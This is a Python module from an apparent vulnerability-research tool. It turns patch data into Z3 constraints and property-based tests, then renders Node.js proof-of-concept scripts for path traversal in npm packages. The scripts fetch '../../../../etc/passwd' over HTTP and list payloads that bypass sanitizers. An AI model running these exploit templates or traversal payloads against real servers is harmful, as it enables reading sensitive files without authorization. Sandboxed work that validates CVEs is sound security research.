"""CWE-22 — Path Traversal strategy.

Three-stage decomposition:

* **Stage A** (``constraints``)  — patch-derived SMT2 formula. Encodes the
  traversal-escape requirement plus any ``startsWith`` / prefix guard the
  patch added. Does **NOT** pin a concrete target file; that would collapse
  Stage B into a literal echo.
* **Stage B** is the upstream Z3 solver (``synthesis/z3_solver.py``).
  It returns an abstract model — typically a short string like ``"../"``.
* **Stage C** (``build_pov_template``) — instantiate the abstract model
  with a canonical target. ``_CANONICAL_TARGET`` is the **engineering
  default** here, not part of the constraint.
"""
from __future__ import annotations

import re

from .base import PoVStrategy


_PWN_MARKER = "DELTAPOV_TRIGGERED"
# Canonical Stage-C default. ``/etc/passwd`` is the de-facto proof target for
# path traversal: world-readable on every Linux/Docker image and carrying a
# stable ``root:`` marker the oracle can grep deterministically. It is the
# standard demonstration file in OWASP and PortSwigger references:
#   - https://owasp.org/www-community/attacks/Path_Traversal
#   - https://portswigger.net/web-security/file-path-traversal
# NOTE: NodeMedic-FINE does not cover CWE-22 (its oracle is a code/command
# execution marker, ``touch /tmp/success``), so there is no path-traversal
# baseline to align this target against — the choice rests on the OWASP/
# PortSwigger convention above, not on baseline parity. The traversal payload
# over-provisions ``../`` (4 levels) because ``..`` is idempotent at the
# filesystem root, so over-climbing is safe while under-climbing fails. Lives
# outside the Z3 constraint by design — see module docstring.
_CANONICAL_TARGET = "../../../../etc/passwd"


_STARTSWITH_RE = re.compile(r"""startsWith\(\s*['"]([^'"]+)['"]\s*\)""")


def _extract_prefix_guards(sig) -> list[str]:
    """Pull ``startsWith("...")`` literals from patch guard text (Δ).

    These are the prefixes the patch installed as a safe-root check. The
    Stage-A constraint negates them so Z3 must produce a path that
    escapes the patched guard. Best-effort: returns ``[]`` when no guard
    literal is recoverable, in which case Stage A falls back to the
    generic traversal requirement.
    """
    prefixes: list[str] = []
    for text in (sig.delta or []) + (sig.not_san or []):
        prefixes.extend(_STARTSWITH_RE.findall(text or ""))
    return prefixes


class PathTraversalStrategy(PoVStrategy):
    cwe_id = "CWE-22"
    # Structural injection (Π=∅): direct path-traversal needs no value-level
    # solving — the work is in shaping the input (``../`` escape). The
    # dispatcher routes it to the PBT generator. (Per-package server call-shape
    # is an EXECUTE-side harness concern, orthogonal to backend choice.)
    pbt_primary = True

    candidate_sinks = ("readFile", "readFileSync", "createReadStream", "open",
                       "promises.readFile", "stat", "lstat")

    def build_generator_spec(self, sig, introspection: dict | None = None,
                             seed: int = 8821345) -> dict:
        """Compile the TaintSignature into a path-traversal PBT generator spec.

        Rule 2 realised for PBT: Σ -> path input domain, Δ (the patch's path
        sanitizer) -> ``segment_domain`` bias, ¬San -> escape property, Π ->
        unused here. The Δ->bypass mapping is a fixed Rule 2 catalog; detection
        of which sanitizer the patch added is mechanical. Pure + deterministic.

        Bypass families:
          - prefix_check  (startsWith('/safe/'))  -> '/safe/' + '../../' escape
          - single_replace (replace("..","") no loop) -> >=2 '..' so one survives
          - generic        -> plain '../'
        """
        delta = " ".join((sig.delta or []) + (sig.not_san or []))
        prefixes = _extract_prefix_guards(sig)
        if prefixes:
            family = "prefix_check"
            segments = [p.rstrip("/") + "/../../" for p in prefixes]
        elif ".replace(" in delta and not re.search(r"\b(while|for)\b", delta):
            family = "single_replace"
            # >=2 '..' pairs so a single-pass strip leaves a live traversal
            segments = ["....//", "......///", "....", "......"]
        else:
            family = "generic"
            segments = ["../", "..\\"]

        target = {"package": sig.package}
        if introspection:
            for k in ("api", "version", "shape", "call_shape"):
                if introspection.get(k):
                    target[k] = introspection[k]
        # call_shape selects the harness EXECUTE path:
        #   - "serve" / "configure_filepath" (default): direct file-read export.
        #   - "http_server": no direct export — start the server and drive it over
        #     real HTTP (the generic server-harness, mainPathServer). Most CVE
        #     file-servers (hostr, glance, m-server, ...) need this.
        call_shape = (introspection or {}).get("call_shape")
        spec = {
            "cwe": self.cwe_id,
            "bypass_family": family,
            "segment_domain": segments,        # generator biases toward these (from Δ)
            "bias": {"bypass": 3, "random": 1},
            "max_depth": 8,                     # max segment repeats before the target
            # path_prefix: prepended to the generated path. Some sinks concatenate
            # the user path directly onto a root (serve-here: ${RootFolder}${path}),
            # so the path must lead with '/' to be a valid escape. Empty by default.
            "path_prefix": (introspection or {}).get("path_prefix", ""),
            "target_file": "etc/passwd",        # canonical proof target (Stage-C convention)
            "marker": "root:",                  # oracle greps this in the leaked file
            "property_id": "path_traversal_escape",
            "target": target,
            "seed": seed,
        }
        if call_shape:
            spec["call_shape"] = call_shape    # top-level so main() routes the shape
        # start: how the http_server shape boots the package (auto-require by
        # default; some packages need a start export + options). Passed through
        # verbatim from introspection; ignored by the direct-call shapes.
        if introspection and introspection.get("start"):
            spec["start"] = introspection["start"]
        if introspection and introspection.get("num_runs"):
            spec["numRuns"] = introspection["num_runs"]
        return spec

    def build_replay_pov(self, spec: dict, witness: dict) -> str:
        """Deterministic standalone PoV from a path-traversal witness (no LLM).

        Two shapes, selected by ``spec['call_shape']``:
        - ``http_server`` — start the package's server and replay the shrunk
          path as a RAW HTTP GET (the server-harness shape).
        - else (direct export) — call the package's file-read sink with the
          escaping path.
        Both print SUCCESS_MARKER iff the leaked content carries the canonical
        marker (``root:`` from /etc/passwd).
        """
        import json as _json
        target = spec.get("target", {}) or {}
        pkg = target.get("package", "PACKAGE")
        api = target.get("api")
        marker = spec.get("marker", "root:")
        call_shape = spec.get("call_shape") or target.get("call_shape")
        path_str = ((witness or {}).get("path")
                    or (witness or {}).get("value")
                    or "../../../../etc/passwd")

        if call_shape == "http_server":
            start = spec.get("start") or {}
            return f"""\
// Deterministic PoV (PBT backend, http_server shape) for {spec.get('cwe', self.cwe_id)}.
// Starts the package server, replays the shrunk witness path over raw HTTP; no LLM.
// Run: node pov.js
const http = require('http'), net = require('net'), fs = require('fs'), os = require('os'), path = require('path');
// Mirror the harness: serve from a controlled root (mkdtemp/public) and chdir
// into it BEFORE require, so the shrunk witness path reproduces the same escape
// depth the generator found (avoids stage-A/stage-B cwd drift).
const _root = fs.mkdtempSync(path.join(os.tmpdir(), 'dt_pov_'));
const _safe = path.join(_root, 'public');
fs.mkdirSync(_safe);
fs.writeFileSync(path.join(_safe, 'index.html'), 'hello');
try {{ process.chdir(_safe); }} catch (e) {{}}
let port = null;
const orig = net.Server.prototype.listen;
net.Server.prototype.listen = function (...a) {{
  const ret = orig.apply(this, a);
  const ap = (typeof a[0] === 'number') ? a[0] : (a[0] && a[0].port);
  if (ap) port = ap;
  this.once('listening', () => {{ try {{ const ad = this.address(); if (ad && ad.port) port = ad.port; }} catch (e) {{}} }});
  return ret;
}};
let mod; try {{ mod = require({_json.dumps(pkg)}); }} catch (e) {{}}
const start = {_json.dumps(start)};
// Mirror the harness start logic so the witness reproduces (handler/factory/api
// modes + serve-root sentinel -> _safe). Keeps stage-A and this replay in sync.
const SERVE_ROOT = '__DELTAPOV_SERVE_ROOT__';
function _resolve(o) {{
  if (!o || typeof o !== 'object') return (o === SERVE_ROOT ? _safe : o);
  const out = Array.isArray(o) ? [] : {{}};
  for (const k of Object.keys(o)) out[k] = _resolve(o[k]);
  return out;
}}
const _opts = _resolve(start.options || {{}});
function _wrap(h) {{
  net.Server.prototype.listen = orig;
  const srv = http.createServer((req, res) => {{ try {{ h(req, res); }} catch (e) {{ try {{ res.statusCode = 500; res.end('e'); }} catch (_) {{}} }} }});
  srv.listen(0, '127.0.0.1', () => {{ port = srv.address().port; }});
}}
if (start.mode === 'handler') {{
  const h = start.handler ? (mod && mod[start.handler]) : (typeof mod === 'function' ? mod : null);
  if (typeof h === 'function') _wrap(h);
}} else if (start.mode === 'factory') {{
  const f = start.factoryExport ? (mod && mod[start.factoryExport]) : (typeof mod === 'function' ? mod : null);
  if (typeof f === 'function') {{ let p; try {{ p = f(_opts); }} catch (e) {{}} if (typeof p === 'function') _wrap(p); }}
}} else if (start.mode === 'apply') {{
  const fn = start.export ? (mod && mod[start.export]) : (typeof mod === 'function' ? mod : null);
  if (typeof fn === 'function' && Array.isArray(start.args)) {{
    _wrap((req, res) => {{
      const args = start.args.map(a => a === '__REQ__' ? req : a === '__RES__' ? res
                                     : a === SERVE_ROOT ? _safe : a);
      fn.apply(null, args);
    }});
  }}
}} else if (start.api && mod && typeof mod[start.api] === 'function') {{ try {{ mod[start.api](_opts); }} catch (e) {{}} }}
else if (typeof mod === 'function') {{ try {{ mod(_opts); }} catch (e) {{}} }}
(async () => {{
  for (let i = 0; i < 60 && !port; i++) await new Promise(r => setTimeout(r, 50));
  let body = "";
  if (port) {{
    await new Promise(res => {{
      const p = {_json.dumps(path_str)};
      const rq = http.get({{ host: '127.0.0.1', port, path: (p.charAt(0) === '/' ? p : '/' + p) }}, (resp) => {{
        resp.on('data', b => {{ body += b; }}); resp.on('end', res);
      }});
      rq.on('error', res); setTimeout(res, 1500);
    }});
  }}
  if (body.indexOf({_json.dumps(marker)}) !== -1) {{
    // Print BOTH the marker AND the leaked line: the oracle greps for the
    // success marker AND the canonical file marker ('root:').
    console.log("{_PWN_MARKER}");
    console.log(String(body).split("\\n")[0]);
  }} else {{
    console.log("no_trigger");
  }}
  process.exit(0);
}})();
"""

        target_expr = f"mod[{_json.dumps(api)}]" if api else "mod"
        return f"""\
// Deterministic PoV (PBT backend) for {spec.get('cwe', self.cwe_id)} — path traversal.
// Rendered from the shrunk witness path; no LLM, no random seed. Run: node pov.js
const mod = require({_json.dumps(pkg)});
const target = {target_expr};
let out = "";
try {{ out = String(target({_json.dumps(path_str)})); }} catch (e) {{}}
if (out.indexOf({_json.dumps(marker)}) !== -1) console.log("{_PWN_MARKER}");
else console.log("no_trigger");
"""

    def constraints(self, sig):
        # Stage A: patch-derived constraint extraction. Universal piece
        # = "path escapes its intended root" expressed as containment of
        # the traversal segment. Patch-specific piece = negation of any
        # ``startsWith(prefix)`` guard the diff added. Z3 must produce a
        # path that satisfies BOTH — the abstract model varies per CVE
        # because each patch installs a different prefix.
        #
        # NOTE: this constraint targets the *vulnerable* version (the patch's
        # sanitizer is ABSENT there), so it stays satisfiable and PoV synthesis
        # proceeds. The orthogonal "is the patch complete?" question (modelling
        # the patch's replace-sanitizer, which can be UNSAT) is a SEPARATE
        # offline analysis — see scripts/analysis/verify_replace_case_study.py — and is
        # deliberately NOT wired here, so a complete patch never suppresses a
        # PoV that the vulnerable code actually admits.
        clauses = [
            "(declare-const path String)",
            '(assert (str.contains path "../"))',
        ]
        for prefix in _extract_prefix_guards(sig):
            # Re-encode the literal safely for SMT-LIB2 (escape backslashes
            # and quotes — both are valid in JS path strings).
            safe = prefix.replace("\\", "\\\\").replace('"', '\\"')
            clauses.append(f'(assert (not (str.prefixof "{safe}" path)))')
        return "\n".join(clauses)

    def build_pov_template(self, sig, model: dict, introspection: dict | None = None) -> str:
        """Stage C: instantiate the abstract model with a concrete target.

        ``model['path']`` is whatever Stage B produced — typically just
        ``"../"`` or a short escape stub. We fill the canonical default
        only when the model is too short to reach a real file. The
        scaffold tells the LLM both invocation shapes (direct file API
        and HTTP handler) so it doesn't have to guess.

        ``introspection`` lets
        the strategy pick a CLI-shape variant when ``require(pkg)`` has a
        side-effect (auto-starts a server) instead of exposing a handler.
        Falls back to the library-shape template when introspection is
        absent or shape is unknown.
        """
        pkg = sig.package or "PACKAGE"
        abstract = model.get("path") or ""
        # Stage C heuristic: if Z3 returned only the traversal stub, fill
        # in the canonical Linux target. This is an engineering choice,
        # NOT part of the Stage-A constraint.
        if abstract and "etc" in abstract:
            target = abstract
        else:
            target = _CANONICAL_TARGET

        shape = (introspection or {}).get("shape")
        if shape == "cli":
            return self._build_cli_template(sig, pkg, target)
        return self._build_library_template(sig, pkg, target)

    def _build_library_template(self, sig, pkg: str, target: str) -> str:
        return f"""\
// Auto-generated PoV skeleton for {sig.cve_id or 'unknown CVE'} ({self.cwe_id})
// Package: {pkg}
const http = require('http');
const net = require('net');
let leaked = "";

// --- Auto-start-server hook -------------------------------------------------
// Some packages (e.g. static-file servers) START an HTTP server as a side
// effect of require() or a trivial call. Mock req/res cannot drive an already
// listening server, so we hook Server.prototype.listen to capture the bound
// port and later issue a REAL traversal request to it. Installed BEFORE the
// require() below so the package's own listen() call is intercepted.
let _port = null;
const _origListen = net.Server.prototype.listen;
net.Server.prototype.listen = function(...a) {{
    const ret = _origListen.apply(this, a);
    const argPort = (typeof a[0] === 'number') ? a[0] : (a[0] && a[0].port);
    if (argPort) _port = argPort;
    // Covers OS-assigned (port 0) — read the real port once bound.
    this.once('listening', () => {{ try {{ const ad = this.address(); if (ad && ad.port) _port = ad.port; }} catch (e) {{}} }});
    return ret;
}};

const target = require('{pkg}');   // auto-start servers bind here → _port set

// Async-aware completion gate for the HANDLER path (no auto-start server):
// resolves when res.end is called OR after a 2 s fallback.
let _done;
const _ready = new Promise(r => {{ _done = r; }});

// Mock res for handler-style packages (override as needed; MUST call _done()).
const req = {{ method: 'GET', url: '/{target}', headers: {{}} }};
const res = {{
    statusCode: 200,
    headers: {{}},
    setHeader(n, v) {{ this.headers[n] = v; }},
    writeHead(s, h) {{ this.statusCode = s; if (h) Object.assign(this.headers, h); }},
    write(chunk) {{ if (chunk) leaked += chunk; }},
    end(chunk) {{ if (chunk) leaked += chunk; _done(); }},
}};

// {{{{TRIGGER_CALL}}}}: invoke the package's vulnerable API. Three shapes —
// pick the one matching the package:
//
//  (a) Direct file API (sync / Promise / Buffer):
//        leaked = target.readFile('{target}');  // await if it returns a Promise
//
//  (b) HTTP handler (you pass req/res): reuse the mocks above; res.end → _done().
//
//  (c) Auto-start server: leave this EMPTY — require() above already started
//      the server; the probe below hits the captured port automatically.
//
// Catch errors silently — the gate + oracle below still run.
try {{
    {{{{TRIGGER_CALL}}}}
}} catch (e) {{
    // suppress: oracle check below decides success/failure
}}

(async () => {{
    // Give an auto-started server a tick to bind, then probe its real port.
    await new Promise(r => setTimeout(r, 300));
    if (_port) {{
        await new Promise(resolve => {{
            // Explicit `path` is sent raw (Node does NOT normalise `..` here),
            // so the traversal sequence reaches the server unmodified.
            const rq = http.get({{ host: '127.0.0.1', port: _port, path: '/{target}' }}, (resp) => {{
                resp.on('data', b => {{ leaked += b; }});
                resp.on('end', resolve);
            }});
            rq.on('error', resolve);
            setTimeout(resolve, 1500);
        }});
    }} else {{
        await Promise.race([_ready, new Promise(r => setTimeout(r, 2000))]);
    }}
    if (String(leaked).includes("root:")) {{
        console.log("{_PWN_MARKER}");
        console.log(String(leaked).split("\\n")[0]);
    }} else {{
        console.log("no_trigger");
    }}
    // Force-exit: a listening server keeps the event loop alive; without this
    // the process hangs to the sandbox timeout (false `validation_timeout`).
    process.exit(0);
}})();
"""

    def _build_cli_template(self, sig, pkg: str, target: str) -> str:
        """CLI-shape variant.

        Used when introspection reports ``shape="cli"`` — package's ``main``
        points to a bin script and ``require()`` either has no useful exports
        or auto-starts a server. PoV must:
            1. spawn the bin under a temp working directory,
            2. wait for the server to bind a port (parse stdout),
            3. issue HTTP GET with the traversal path,
            4. inspect the response body for the leaked file marker.

        The whole script runs under a 5 s hard deadline so a CLI that never
        prints "Listening on" still terminates cleanly (handed off to the
        sandbox-level timeout otherwise). Kills the child before exit so the
        Docker container can shut down without a stale pid.
        """
        bin_field = (sig.cve_id or "")  # only used in comment for traceability
        # Resolve the absolute bin path INSIDE node_modules: read package.json
        # at runtime so we don't have to hardcode `bin/<name>`. Falls back to
        # the package's top-level `main` entry when `bin` is absent.
        return f"""\
// Auto-generated PoV skeleton for {sig.cve_id or 'unknown CVE'} ({self.cwe_id})
// Package: {pkg} (shape=cli — spawn binary + HTTP probe)
const fs = require('fs');
const path = require('path');
const http = require('http');
const {{ spawn }} = require('child_process');

let leaked = "";
let done = false;

function finish(reason) {{
    if (done) return;
    done = true;
    if (String(leaked).includes("root:")) {{
        console.log("{_PWN_MARKER}");
        console.log(String(leaked).split("\\n")[0]);
    }} else {{
        console.log("no_trigger:" + reason);
    }}
    try {{ child && child.kill('SIGKILL'); }} catch (e) {{}}
    process.exit(0);
}}

// Locate the package's bin entrypoint. ``bin`` may be a string OR an object
// keyed by command name; pick the first executable either way.
const pkgRoot = path.dirname(require.resolve('{pkg}/package.json'));
const pkgJson = JSON.parse(fs.readFileSync(path.join(pkgRoot, 'package.json'), 'utf8'));
let binPath = null;
if (typeof pkgJson.bin === 'string') {{
    binPath = path.join(pkgRoot, pkgJson.bin);
}} else if (pkgJson.bin && typeof pkgJson.bin === 'object') {{
    const first = Object.values(pkgJson.bin)[0];
    if (typeof first === 'string') binPath = path.join(pkgRoot, first);
}}
if (!binPath && pkgJson.main) {{
    binPath = path.join(pkgRoot, pkgJson.main);
}}
if (!binPath) {{ finish("no_bin_resolved"); return; }}

// Spawn the CLI in a temp directory we control so it serves a known root.
// The traversal payload then has to escape that root to reach /etc/passwd.
const cwd = '/tmp';
const child = spawn(process.execPath, [binPath], {{
    cwd,
    env: {{ ...process.env, PORT: '3000' }},
    stdio: ['ignore', 'pipe', 'pipe'],
}});

let stdoutBuf = "";
child.stdout.on('data', (chunk) => {{
    stdoutBuf += chunk.toString();
    if (!probed && /listening|started|server.*on|\\b3000\\b/i.test(stdoutBuf)) {{
        probed = true;
        probe();
    }}
}});
child.stderr.on('data', () => {{ /* swallow */ }});
child.on('error', (err) => finish("spawn_error:" + err.code));
child.on('exit', () => {{ if (!done) finish("child_exited"); }});

let probed = false;
function probe() {{
    // Give the server one extra tick to actually bind() before connecting.
    setTimeout(() => {{
        const req = http.request({{
            host: '127.0.0.1', port: 3000, method: 'GET',
            path: '/{target}',
        }}, (res) => {{
            res.on('data', (b) => {{ leaked += b.toString(); }});
            res.on('end', () => finish("http_done"));
        }});
        req.on('error', (err) => finish("http_error:" + err.code));
        req.end();
    }}, 100);
}}

// Hard deadline: if the server never starts listening, give up so we don't
// hit the sandbox's 10 s container timeout.
setTimeout(() => finish("startup_timeout"), 5000);
"""

    def oracle(self, sandbox_output: str) -> bool:
        return _PWN_MARKER in sandbox_output and "root:" in sandbox_output
